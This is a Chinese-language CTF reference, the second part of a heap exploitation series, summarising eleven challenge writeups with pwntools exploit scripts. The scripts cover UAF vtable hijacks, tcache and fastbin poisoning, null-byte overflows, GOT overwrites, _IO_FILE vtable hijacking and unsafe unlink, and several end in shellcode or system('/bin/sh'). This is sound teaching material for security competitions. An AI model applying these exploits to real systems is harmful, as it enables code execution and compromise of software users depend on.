# 堆利用技术（第 2 部分）

[heap-techniques.md](heap-techniques.md) 的续篇。第 2 部分汇集了从各篇 writeup 中提炼的 CTF 特有 UAF、tcache 以及自定义分配器变体。

## 目录
- [UAF Vtable 指针编码 Shell 参数（BCTF 2017）](#uaf-vtable-pointer-encoding-shell-argument-bctf-2017)
- [未初始化 Chunk 残留指针泄露（picoCTF 2018）](#uninitialized-chunk-residue-pointer-leak-picoctf-2018)
- [tcache strcpy 空字节溢出 + 向后合并（HITCON 2018）](#tcache-strcpy-null-byte-overflow--backward-consolidation-hitcon-2018)
- [相邻结构体函数指针溢出实现 libc 泄露 + GOT 覆盖（RITSEC 2018）](#adjacent-struct-fn-pointer-overflow-for-libc-leak--got-overwrite-ritsec-2018)
- [隐藏菜单选项 1337 用于 Tcache 投毒（FireShell 2019）](#hidden-menu-option-1337-for-tcache-poisoning-fireshell-2019)
- [Tcache Double-Free + 伪造 _IO_FILE Vtable 劫持 stdout（BCTF 2018）](#tcache-double-free--fake-_io_file-vtable-stdout-hijack-bctf-2018)
- [Tcache-to-Fastbin 晋升跨 bin 攻击（BCTF 2018）](#tcache-to-fastbin-promotion-cross-bin-attack-bctf-2018)
- [6 位索引 OOB + written_bytes 累加器实现函数指针递增（Codegate 2019）](#6-bit-index-oob--written_bytes-accumulator-for-fn-pointer-increment-codegate-2019)
- [IS_MMAPED 位翻转在 calloc 分配的 chunk 上实现 Unsorted Bin 泄露（0CTF 2017）](#is_mmaped-bit-flip-for-unsorted-bin-leak-on-callocd-chunk-0ctf-2017)
- [仅覆盖堆指针 LSB 绕过文件名正则约束的 Fastbin（BSidesSF 2019）](#filename-regex-constrained-fastbin-via-lsb-only-heap-pointer-overwrite-bsidessf-2019)
- [自定义分配器 Unsafe Unlink 攻击 GOT（DEF CON Qualifier 2014）](#custom-allocator-unsafe-unlink-to-got-def-con-qualifier-2014)

关于 FILE 结构体（_IO_FILE）利用，见 [heap-fsop.md](heap-fsop.md)。关于基础 house（Apple 2、Einherjar、Orange、Spirit、Lore、Force）、unsafe unlink、tcache stashing 和 musl，见 [heap-techniques.md](heap-techniques.md)。

---

## UAF Vtable 指针编码 Shell 参数（BCTF 2017）

**模式：** UAF 之后，heap spray 在 +3 字节偏移处用 `system()` 地址填满内存。vtable 指针地址 `0x??006873` 在对象起始处编码了 ASCII `"sh\x00"`，因此通过 vtable 调用 `system()` 就会执行 `system("sh")`。

```python
from pwn import *

# Heap spray: fill 16MB with system() address at offset +3
# Each spray chunk: 3 bytes padding + 8 bytes system_addr, repeated
spray_unit = b"\x00" * 3 + p64(system_addr)
spray_data = spray_unit * (0x1000000 // len(spray_unit))

# Trigger heap spray via application interface
for i in range(spray_count):
    alloc(spray_data[:chunk_size])

# UAF object at address 0xXX006873
# Bytes at object start: 73 68 00 XX = "sh\x00..."
# When vtable call dispatches: system(this) → system("sh")

# Trigger: free the target object, then invoke its virtual method
free(target_obj)
trigger_vtable_call(target_obj)  # calls system("sh")
```

**关键洞察：** vtable 指针值本身即作为 `system()` 的字符串参数。通过安排 heap spray 使对象落在低字节包含 `0x6873`（ASCII "sh"）的地址上，对象地址就同时充当了合法的 shell 命令字符串。这省去了单独构造受控字符串的需要——指针本身就是参数。

**识别时机：** 带有虚方法的 C++ 对象存在 UAF，你能控制堆布局但无法控制对象 `this` 指针处的确切内容。如果 `system()` 以 `this` 作为第一个参数被调用（在 vtable 分发中很常见），则对象地址只需能解码为合法命令字符串即可。

**参考：** BCTF 2017

关于 FILE 结构体（_IO_FILE）利用，见 [heap-fsop.md](heap-fsop.md)：fastbin stdout vtable 劫持、_IO_buf_base 空字节覆盖、glibc 2.24+ vtable 校验绕过、针对 stdin FILE 字段的 unsorted-bin 攻击，以及相关的 UAF/引用计数缺陷。

---

## 未初始化 Chunk 残留指针泄露（picoCTF 2018）

**模式：** 联系人管理器在堆上分配一个结构体 `{name, bio}`，但只写入 `name`，使 `bio` 保持未初始化。经过一次先删除再创建的循环后，新的分配会复用仍然残留着上一个联系人悬垂指针的 chunk。应用程序的 `print_contact()` 会解引用 `bio`，将分配器残留物转化为受控的堆/libc 读取。

```c
struct contact { char *name; char *bio; };    // bio never zeroed

void create() {
    struct contact *c = malloc(sizeof *c);
    c->name = malloc(NAME_SZ);
    read_line(c->name, NAME_SZ);
    // bio left uninitialized!
}

void print(struct contact *c) { puts(c->bio); }   // leaks stale pointer target
```

```python
from pwn import *
io = process("./contacts")

# 1. Prime the heap: create a contact whose name chunk will later be reused
#    as the struct for the next contact.
io.sendline("create");  io.sendline("A" * 0x18)
io.sendline("delete 0")

# 2. Create a new contact — it grabs the previously freed chunk. The old
#    name bytes now live in the struct's `bio` field.
io.sendline("create");  io.sendline("B" * 0x10)

# 3. Print → leaks the residue as if it were a bio string.
io.sendline("print 0")
leak = u64(io.recvline().ljust(8, b"\x00"))
log.success(f"heap leak: {leak:#x}")
```

**关键洞察：** 未初始化字段是一种反向的 write-what-where 原语——攻击者无法选择字段中*存放什么*，但可以*放置* chunk，使有用的字节最终落入其中。以任何满足以下条件的结构体字段为目标：(a) 稍后被读取但从未被写入；(b) 受 chunk 复用影响。常见罪魁祸首：手写的 `malloc` + `read_line` 组合、非默认构造函数中跳过初始化的 C++ 类，以及先零初始化再部分写入的缓存。

**参考：** picoCTF 2018 — Contacts，writeup 11585

---

## tcache strcpy 空字节溢出 + 向后合并（HITCON 2018）

**模式：** `strcpy(dst, user_name)` 会追加一个末尾 NUL，该 NUL 恰好落在已分配 chunk 之后一字节，从而清除下一个 chunk 的 size 字段中的 `PREV_INUSE`。配合伪造的 `prev_size`，`free()` 会跨越一个驻留在 tcache 中的 chunk 触发向后合并，产生两块重叠的堆区域。拆分出一个剩余 chunk 可使 main_arena 指针保留在其中一个重叠分配的 `fd`/`bk` 中，在 tcache 时代获得 unsorted-bin 式的 libc 泄露。

```c
// Allocation pattern (glibc 2.27 tcache)
char *a = malloc(0xF8);            // victim 1
char *b = malloc(0x18);            // small header chunk with PREV_INUSE
strcpy(a, payload);                // 0xF8 bytes + '\0' overflows into b->size
```

```python
from pwn import *

io = process("./children_tcache")
libc = ELF("./libc-2.27.so")

# 1. Zero the 0xda memset residue with repeated smaller allocations.
for size in (0x70, 0x60, 0x50, 0x40):
    io.sendline("add"); io.sendline(str(size)); io.sendline(b"\x00" * size)

# 2. Set up two adjacent chunks:
io.sendline("add"); io.sendline("0xF8"); io.sendline(b"A" * 0xF8)     # victim 1
io.sendline("add"); io.sendline("0x18"); io.sendline(b"B" * 0x18)     # header

# 3. Free victim 1 into the smallbin (needs a > 0x408 sibling to bypass tcache).
io.sendline("add"); io.sendline("0x420"); io.sendline(b"X" * 0x420)
io.sendline("del 0")                         # smallbin → keeps libc fd/bk

# 4. Overflow via strcpy: clears PREV_INUSE, forges prev_size → backward consolidate
overflow = b"A" * 0xF0 + p64(0x100)           # fake prev_size
io.sendline("edit 1"); io.sendline(overflow)
io.sendline("del 1")                         # consolidate: now we overlap

# 5. Re-allocate the coalesced region and read the libc pointer that still
#    lives in the old fd/bk location.
io.sendline("add"); io.sendline("0x110"); io.sendline(b"P" * 0x10)
io.sendline("show 0")
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
libc.address = leak - (libc.symbols["main_arena"] + 0x60)
log.success(f"libc base {libc.address:#x}")
```

**关键洞察：** tcache 绕过了大多数 2.27 之前的合并技巧，但 `strcpy` 空字节溢出依然可行，因为它作用于*下一个 chunk 的头部*，而不是当前 chunk 的 in-use 标志。结合对 glibc 2.26+ memset 残留（glibc 在释放时使用的 `0xda` 模式）的仔细清零，即使在 tcache 世界中也能复用经典的差一空字节技术。关键大小是：足够大以跳过 tcache（被释放的 chunk >0x408），同时足够小以紧邻溢出目标。

**参考：** HITCON CTF 2018 — Children Tcache，writeup 11929

---

## 相邻结构体函数指针溢出实现 libc 泄露 + GOT 覆盖（RITSEC 2018）

**模式：** 用 `cgo` 编译的 Go 二进制会将名字缓冲区紧邻一个结构体放置，该结构体的第一个字段是函数指针（C 风格 vtable）。溢出名字字段会破坏下一个结构体的函数指针。第一次覆盖 → 将调用重定向到 `puts(got['free'])` 以泄露 libc。第二次覆盖 → 将 free 的 GOT 项指向 `system`，然后释放一个内容为 `"/bin/sh"` 的 chunk。

```python
# 1. Leak libc
payload = b'A'*name_size + p64(puts_plt) + p64(pop_rdi_ret) + p64(free_got)
io.send(payload); io.recvuntil(b'name: '); libc = u64(io.recv(6).ljust(8, b'\x00'))

# 2. Overwrite free@GOT with system
libc_base = libc - libc_syms['puts']
io.send(b'A'*name_size + p64(libc_base + libc_syms['system']))

# 3. Free a chunk whose contents are "/bin/sh\x00"
io.sendline('/bin/sh')
io.sendline('delete 0')
```

**关键洞察：** cgo 二进制经常在 Go 分配的缓冲区旁边出现 C 风格的结构体，因此经典的 C 堆技术在针对 Go 服务器时仍然有效。在反编译中寻找 `GoString` + `char*` + 函数指针的模式；其布局通常是确定性的。

**参考：** RITSEC CTF 2018 — Yet Another HR Management Framework，writeups 12283, 12287

---

## 隐藏菜单选项 1337 用于 Tcache 投毒（FireShell 2019）

**模式：** 可见菜单将分配数量限制为几个 chunk，但反汇编揭示了一个未文档化的选项（`1337`），它会调用 `malloc` 和 `edit` 而不更新计数器——实际上给了你无限分配。结合普通的 tcache UAF，这让你可以灌满 tcache，用 BSS 目标覆盖某个条目的 `fd`，并 `malloc` 任意地址。

```python
def hidden(sz, data):
    p.sendlineafter(b'>', b'1337')
    p.sendlineafter(b'size:', str(sz).encode())
    p.sendafter(b'data:', data)

free(0); free(1)
hidden(0x20, p64(bss_target))   # tcache fd → bss_target
_ = malloc(0x20)                # first chunk back
shell = malloc(0x20)            # returns bss_target
```

**关键洞察：** 在假设题目存在“速率限制”之前，始终转储菜单解析逻辑以寻找未文档化的分支。像 `1337`、`9999`、`0xdead` 这样的数字选项都是作者为调试题目而预留的经典绕过手段。

**参考：** FireShell CTF 2019 — babyheap，writeup 12962

---

## Tcache Double-Free + 伪造 _IO_FILE Vtable 劫持 stdout（BCTF 2018）

**模式：** 分配预算很小，fastbin + tcache 可用。将一个 fastbin chunk 双重释放到 tcache 中，malloc 获得一个指向 `_IO_2_1_stdout_` 的 tcache 条目，然后将 stdout 的 `vtable` 指针覆盖为一个伪造跳转表，其中 `_IO_file_overflow` → `system`。下一次 printf 调用即执行 `system("/bin/sh")`。

```python
# 1. Free A twice (bypasses fastbin double-free via tcache)
free(A); free(A)
# 2. Malloc returns A; write stdout addr as next fd
edit(A, p64(stdout))
# 3. Next malloc returns stdout
malloc()
malloc()  # returns &stdout
edit(stdout, fake_file_struct(vtable=fake_vt))
```

伪造 vtable 条目：`_IO_file_overflow = system` 对应的槽位。

**关键洞察：** tcache 跳过了 fastbin 安全检查，因此直接对 tcache 的双重释放可以生效，无需通常的 size 字段技巧。由此产生的 write-where 原语可以轻易触及 libc 中的 `_IO_2_1_stdout_`。

**参考：** BCTF 2018 — easiest，writeup 12489

---

## Tcache-to-Fastbin 晋升跨 bin 攻击（BCTF 2018）

**模式：** 只有约 2 次分配机会——对于传统的 tcache dup 来说太少。改为填满 tcache，溢出到 fastbin，构造其头部指向已知结构体内部的 chunk。当 fastbin 分配在（未来的某次 free 之后）晋升回 tcache 时，malloc 会返回头部地址。

```python
for _ in range(7): free(tcache_chunks[_])   # fill tcache bin
free(fastbin_chunk)                         # goes to fastbin
edit(fastbin_chunk, p64(target_hdr))        # poison fastbin fd
# Drain tcache so next free of fastbin_chunk promotes:
for _ in range(7): malloc(size)
free(fastbin_chunk)                         # now lands in tcache
malloc(size)                                 # returns tcache head = target_hdr
```

**关键洞察：** tcache 和 fastbin 在某些边界处共享大小类别；起始于其中一个的 chunk 常常迁移到另一个。在分配预算紧张时，可将这种晋升用作额外的一步重新分配。

**参考：** BCTF 2018 — three/houseofatum，writeups 12476, 12477

---

## 6 位索引 OOB + written_bytes 累加器实现函数指针递增（Codegate 2019）

**模式（archiver）：** C++ 压缩器维护一个 48 元素的 QWORD 缓存（`cached_qwords[48]`），但缓存读/写操作码接受 6 位索引（0-63），从而能够 OOB 访问周围的对象（`buf`、`buf_size`、`buf_offset_Q`、`written_bytes`、`print_uncomp_fsz`）。所有操作都是 QWORD 对齐的，因此无法直接切片函数指针；改为滥用未使用的 `written_bytes` 计数器作为可编程的偏移累加器，将 `print_uncomp_fsz` 变为 `cat_flag()`。

```python
# OOB write primitives (a2 in [0, 0x3f]):
#   cache_qword(a2, k)            -> cached_qwords[a2] = buf[buf_off_Q - k]
#   save_cached_qword_to_comp(a2) -> buf[++off] = cached_qwords[a2]; written_bytes += 8

# 1. Preallocate buf so it is not realloc'd later (avoids data loss).
# 2. Save print_uncomp_fsz into buf via OOB save_cached_qword_to_comp(0x34).
# 3. Move it back into written_bytes via OOB cache_qword(0x33, 1).
# 4. Emit 0x38 cached QWORDs -> written_bytes += 0x38*8 == 0x1c0 (offset to cat_flag).
# 5. Save the now-incremented written_bytes into buf, then OOB write it back
#    on top of print_uncomp_fsz. Trigger an error path so main() calls it.
payload += save_cached_qword_to_comp(0x34)       # fn ptr -> buf
payload += cache_qword(0x33, 1)                  # buf -> written_bytes
payload += save_cached_qword_to_comp(0) * 0x38   # written_bytes += 0x1c0
payload += save_cached_qword_to_comp(0x33)       # written_bytes -> buf
payload += cache_qword(0x34, 1)                  # buf -> print_uncomp_fsz
```

**关键洞察：** 当 OOB 写是 QWORD 对齐的，但目标函数距离现有指针仅有 `N*0x10` 字节时，应在同一结构体中寻找一个以已知步长递增的进程局部计数器。将该计数器当作算术垫片，可以把对齐写原语变成字节精确的指针递增，从而在不泄露任何代码地址的情况下绕过 PIE。

**参考：** Codegate CTF 2019 Preliminary — archiver，writeup 13014

---

## IS_MMAPED 位翻转在 calloc 分配的 chunk 上实现 Unsorted Bin 泄露（0CTF 2017）

**模式（BabyHeap2017）：** 全保护二进制（Full RELRO、canary、NX、PIE、ASLR）中存在堆溢出。`calloc` 通常会将新分配的 chunk 清零，从而阻止经典的 unsorted-bin 泄露（其中 fd/bk 与可复用数据重叠）。然而，当 chunk 的 `IS_MMAPED` 标志被设置时，glibc 会跳过清零。溢出前一个 chunk 以翻转已释放 unsorted-bin chunk 上的 `IS_MMAPED`，然后使用 `calloc` 重新分配它——fd/bk 中的 arena 指针得以保留并泄露 libc。

```python
# Layout: A (0x80) | B (0x80 freed -> unsorted) | C (victim with overflow)
# Overflow from A into B's chunk header: set size |= IS_MMAPED (bit 1 of size field)
edit(A, b'A'*0x80 + p64(0) + p64(0x91 | 0x2))    # prev_size=0, size=0x91|IS_MMAPED

# calloc-reallocate B: because IS_MMAPED is set, calloc does NOT memset it.
# B's fd/bk still point to main_arena + 0x58 -> libc leak via view(B).
malloc(0x80)                   # returns B with libc pointer intact in first 16 bytes
libc_base = leak - main_arena_offset

# Follow-up: fastbin dup -> __malloc_hook -> one_gadget
```

**关键洞察：** `calloc` 的清零行为取决于分配器路径。通过堆溢出设置 `IS_MMAPED` 可诱使 `calloc` 将复用的 chunk 当作刚通过 mmap 映射的内存，从而跳过 `memset`，保留先前写入 fd/bk 的任何 arena 指针。只需 2 位的元数据覆盖，就击败了“calloc 阻止泄露”这一假设。

**参考：** 0CTF 2017 Quals — babyheap，writeup 13262

---

## 仅覆盖堆指针 LSB 绕过文件名正则约束的 Fastbin（BSidesSF 2019）

**模式（straw_clutcher）：** 文件服务器的堆中有一个 `RENAME` 处理程序，它对 `old_name` 做两次长度检查，而不是分别检查 `old_name`/`new_name`，从而形成向相邻 `file_t` 的有界堆溢出（`filename[0x20]`、`file_size`、`data`、`free_option`、`prev_file`）。每个文件名都必须匹配 `[A-Za-z0-9]+.[A-Za-z0-9]{3}`，这排除了完整的 fastbin-fd 覆盖——但正则只看到存储在 `filename` 中的**第一个以空字符结尾的字符串**，因此保留的空字符之后的字节不受约束。仅破坏 `prev_file` 的 LSB，使其重新指向 `file->data`（攻击者可控），从而伪造一个 chunk，实现 double-free + 针对 `__malloc_hook` 的 fastbin 攻击。

```python
# 1. Leak libc/heap by overwriting file_size to huge value, then RETR dumps the heap.
# 2. Create file whose data bytes satisfy regex as a fake file_t chunk header.
pc.sendline('PUT EEE.EXE {}'.format(0x48))
pc.send(p64(0x4848482e484848) + p64(0)*4       # fake filename "HHH.HHH"
        + p64(0x68)                             # fake file_size
        + p64(heap + 0x250) + p64(0)            # fake data
        + p64(heap + 0x190))                    # fake prev_file
# 3. Produce two 0x70 freed chunks, then overwrite LSB of file->prev_file via rename:
pc.sendline('RENAME EEE.EXE ' + 'E'*7*8 + 'EEEEE.EXP')
# Only LSB of prev_file changes -> upper bytes preserved, LSB lands inside data.
# 4. DELE the forged entry -> double-free on 0x70 tcache/fastbin.
# 5. Classic fastbin poison onto __malloc_hook - 0x23, then trigger with PUT.
```

**关键洞察：** 当溢出可按字节寻址但必须通过字符类别过滤时，只以堆元数据指针的 LSB 为目标。各 chunk 的堆地址共享高字节，因此单个由攻击者控制的 LSB 就能在同一个 256 字节窗口内重定位指针——足以让它落入你已控制的缓冲区，从而绕过会拒绝完整 8 字节覆盖的正则/字符集约束。

**参考：** BSidesSF 2019 — straw_clutcher，writeup 13763

---

## 自定义分配器 Unsafe Unlink 攻击 GOT（DEF CON Qualifier 2014）

**模式：** 一个使用朴素 `free` 的非 glibc 分配器——直接设置 `mem[fd] = bk`（以及对称的 `mem[bk+4] = fd`），没有任何 safe-unlink 一致性检查。从第 10 个 chunk（0x104 字节）溢出会破坏 chunk 11 的 `fd`/`bk`，使得当 chunk 9 被释放、chunk 11 在合并期间成为其“邻居”时，unlink 写入 `printf@GOT` → 跳转到 shellcode。

```python
from pwn import *
context(arch='i386', os='linux')

printf_got = 0x804c004
array_10_addr = 0x...   # leaked from banner output "loc=0xADDR"

payload  = p32(printf_got - 8)       # fake fd -> target = printf GOT (minus 8 for offset)
payload += p32(array_10_addr + 8)    # fake bk -> value = addr of shellcode jump
payload += b"\xeb\x08" + b"A"*8 + asm(shellcraft.sh())  # jmp +8; pad; shellcode
payload += b"A" * (260 - len(payload))
payload += p32(0)                    # next chunk's size field (prev_in_use = 0)
```

**关键洞察：** 自定义分配器几乎从不实现 glibc 在 2004 年引入的 `fd->bk == chunk && bk->fd == chunk` safe-unlink 检查。经典 `write-what-where`（经由 `unlink(chunk)`）可原样适用——以很快会被调用的 GOT 项为目标（printf、free、puts），并在 8 字节写入槽上将一个简短的 `jmp +8` 烘焙进 shellcode。验证哨兵 chunk 伪造的 `size` 字段，确保分配器仍会合并而不是中止。

**参考：** DEF CON CTF Qualifier 2014 — heap，writeup 13953
